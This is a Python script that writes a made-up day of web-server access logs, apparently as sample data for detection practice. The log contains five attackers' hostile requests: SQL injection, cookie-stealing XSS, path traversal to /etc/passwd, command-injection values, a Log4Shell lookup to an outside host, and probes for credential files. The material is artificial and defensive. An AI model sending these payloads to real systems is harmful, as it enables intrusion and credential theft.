"""Writes samples/logs/access.log: one made-up day of web traffic with five attackers in it.

The output is the same every time. All addresses come from the ranges reserved
for documentation, so none of them belongs to a real machine.
"""

from __future__ import annotations

import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUTPUT = Path(__file__).resolve().parent.parent / "samples" / "logs" / "access.log"
DAY = datetime(2026, 11, 24, tzinfo=timezone.utc)

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:144.0) Gecko/20100101 Firefox/144.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.1 Mobile/15E148 Safari/604.1",
]
PAGES = [
    "/",
    "/products",
    "/products?page=2",
    "/products/41",
    "/products/87",
    "/search?q=usb+cable",
    "/search?q=select+a+gift+from+our+range",
    "/cart",
    "/about",
    "/contact",
    "/blog/black-friday-and-cyber-monday",
    "/static/app.css",
    "/static/app.js",
    "/favicon.ico",
]


def line(ip, when, request, status, size, agent, referer="-"):
    stamp = when.strftime("%d/%b/%Y:%H:%M:%S %z")
    return when, f'{ip} - - [{stamp}] "{request}" {status} {size} "{referer}" "{agent}"'


def build() -> list[str]:
    rng = random.Random(2026)
    rows = []

    # Ordinary visitors, including a few who mistype their password.
    visitors = [f"198.51.100.{n}" for n in range(10, 70)]
    for ip in visitors:
        agent = rng.choice(BROWSERS)
        when = DAY + timedelta(seconds=rng.randrange(6 * 3600, 22 * 3600))
        for _ in range(rng.randrange(3, 12)):
            when += timedelta(seconds=rng.randrange(2, 90))
            page = rng.choice(PAGES)
            status = 304 if page.startswith("/static") and rng.random() < 0.3 else 200
            rows.append(line(ip, when, f"GET {page} HTTP/1.1", status, rng.randrange(400, 48000), agent, "https://shop.example/"))
        if rng.random() < 0.25:
            for status in ([200] if rng.random() < 0.6 else [200, 200]) + [302]:
                when += timedelta(seconds=rng.randrange(5, 30))
                rows.append(line(ip, when, "POST /login HTTP/1.1", status, 1840, agent, "https://shop.example/login"))
        if rng.random() < 0.15:
            when += timedelta(seconds=rng.randrange(5, 30))
            rows.append(line(ip, when, "GET /old-catalogue.pdf HTTP/1.1", 404, 162, agent))

    # 1. Password guessing against the login page; the 61st try gets in.
    start = DAY + timedelta(hours=10, minutes=14)
    agent = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    for n in range(60):
        rows.append(line("203.0.113.9", start + timedelta(seconds=n * 3), "POST /wp-login.php HTTP/1.1", 200, 3912, agent))
    rows.append(line("203.0.113.9", start + timedelta(seconds=183), "POST /wp-login.php HTTP/1.1", 302, 0, agent))
    rows.append(line("203.0.113.9", start + timedelta(seconds=185), "GET /wp-admin/ HTTP/1.1", 200, 51200, agent))

    # 2. sqlmap run against the product page.
    start = DAY + timedelta(hours=13, minutes=2)
    sqlmap = "sqlmap/1.9.4#stable (https://sqlmap.org)"
    payloads = [
        "/products?id=41%27%20AND%201%3D1--%20",
        "/products?id=41%27%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL--%20",
        "/products?id=41%20AND%20SLEEP%285%29",
        "/products?id=41%27%20OR%20%271%27%3D%271",
        "/products?id=41%20UNION%20SELECT%20table_name%20FROM%20information_schema.tables",
        "/products?id=41%2527%2520OR%25201%253D1",
    ]
    for n in range(48):
        payload = payloads[n % len(payloads)]
        status = 200 if n % 6 == 1 else 500
        rows.append(line("203.0.113.77", start + timedelta(seconds=n), f"GET {payload} HTTP/1.1", status, 2210, sqlmap))

    # 3. Hunting for forgotten files; the backup really is there.
    start = DAY + timedelta(hours=3, minutes=40)
    agent = "Mozilla/5.0 (compatible; scanner)"
    hidden = ["/.env", "/.git/config", "/.aws/credentials", "/wp-config.php.bak", "/phpinfo.php", "/server-status", "/.DS_Store"]
    guesses = [f"/{word}" for word in (
        "admin old test dev staging backup2 tmp private api/v1/users console manager shell.php upload.php "
        "info.php config.inc.php db.php login.jsp panel portal secret store.php user.php webadmin"
    ).split()]
    for n, path in enumerate(hidden + guesses):
        rows.append(line("203.0.113.140", start + timedelta(seconds=n * 2), f"GET {path} HTTP/1.1", 404, 162, agent))
    rows.append(line("203.0.113.140", start + timedelta(seconds=80), "GET /backup.sql HTTP/1.1", 200, 8841230, agent))

    # 4. Someone trying payloads by hand in a normal browser.
    start = DAY + timedelta(hours=16, minutes=21)
    agent = BROWSERS[2]
    manual = [
        ("/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 200),
        ("/search?q=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", 200),
        ("/download?file=../../../../etc/passwd", 403),
        ("/download?file=..%2F..%2F..%2Fetc%2Fshadow", 403),
        ("/ping?host=127.0.0.1;cat%20/etc/passwd", 400),
        ("/ping?host=127.0.0.1%7Cwhoami", 400),
    ]
    for n, (path, status) in enumerate(manual):
        rows.append(line("203.0.113.201", start + timedelta(seconds=n * 41), f"GET {path} HTTP/1.1", status, 980, agent))

    # 5. Internet-wide exploit spray: Log4Shell in the browser string, old router bugs.
    start = DAY + timedelta(hours=1, minutes=5)
    rows.append(line("192.0.2.66", start, "GET / HTTP/1.1", 200, 5120, "${jndi:ldap://192.0.2.66:1389/a}"))
    rows.append(line("192.0.2.66", start + timedelta(seconds=1), "POST /boaform/admin/formLogin HTTP/1.1", 404, 162, "-"))
    rows.append(line("192.0.2.66", start + timedelta(seconds=2), "GET /cgi-bin/.%2e/.%2e/.%2e/bin/sh HTTP/1.1", 400, 150, "-"))
    rows.append(line("192.0.2.66", start + timedelta(seconds=3), "GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1", 404, 162, "-"))

    rows.sort(key=lambda row: row[0])
    text = [row[1] for row in rows]
    # Real logs contain junk too: a TLS handshake sent to the plain port, and a cut-off line.
    text.insert(40, '192.0.2.200 - - [24/Nov/2026:06:40:11 +0000] "\\x16\\x03\\x01\\x02\\x00\\x01" 400 150 "-" "-"')
    text.insert(90, "198.51.100.12 - - [24/Nov/2026:07:")
    return text


if __name__ == "__main__":
    OUTPUT.parent.mkdir(parents=True, exist_ok=True)
    OUTPUT.write_text("\n".join(build()) + "\n", encoding="utf-8")
    print(f"wrote {OUTPUT}")
